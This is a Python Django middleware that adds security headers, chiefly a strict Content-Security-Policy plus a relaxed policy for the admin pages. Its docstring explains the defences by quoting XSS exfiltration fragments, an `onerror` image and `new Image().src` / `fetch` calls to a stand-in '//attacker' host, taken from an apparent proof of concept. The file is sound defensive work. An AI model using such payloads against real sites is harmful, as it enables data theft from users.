"""Security response headers, primarily a Content-Security-Policy.

The CSP is the main defence-in-depth layer for this app:
- `script-src 'self'` blocks inline scripts AND inline event handlers (e.g. a
  stored `<img onerror=...>`), so even if escaping regressed, the XSS would not
  execute.
- `img-src`/`connect-src` restricted to the app's own origin block the
  exfiltration channels the PoC uses (`new Image().src='//attacker'`,
  `fetch('//attacker')`).
- `object-src 'none'` / `frame-ancestors 'none'` block plugin/clickjacking
  vectors; `base-uri 'self'` blocks base-tag hijacking.

`connect-src` explicitly lists the request's own ws://wss:// origin so the chat
WebSocket keeps working under the policy.

Django's own admin (/django-admin/) gets a slightly relaxed policy because it
ships some inline scripts; it is not part of the security-relevant surface.
"""


def _strict_csp(host):
    return "; ".join(
        [
            "default-src 'self'",
            "script-src 'self'",
            "style-src 'self' 'unsafe-inline'",  # Ant Design injects inline styles
            "img-src 'self' data: blob:",
            "font-src 'self' data:",
            f"connect-src 'self' ws://{host} wss://{host}",
            "object-src 'none'",
            "base-uri 'self'",
            "frame-ancestors 'none'",
            "form-action 'self'",
        ]
    )


ADMIN_CSP = "; ".join(
    [
        "default-src 'self'",
        "script-src 'self' 'unsafe-inline'",
        "style-src 'self' 'unsafe-inline'",
        "img-src 'self' data:",
        "object-src 'none'",
        "frame-ancestors 'none'",
    ]
)


class SecurityHeadersMiddleware:
    def __init__(self, get_response):
        self.get_response = get_response

    def __call__(self, request):
        response = self.get_response(request)
        if request.path.startswith("/django-admin/"):
            policy = ADMIN_CSP
        else:
            policy = _strict_csp(request.get_host())
        response.setdefault("Content-Security-Policy", policy)
        response.setdefault("Referrer-Policy", "same-origin")
        response.setdefault(
            "Permissions-Policy", "geolocation=(), microphone=(), camera=()"
        )
        response.setdefault("X-Content-Type-Options", "nosniff")
        return response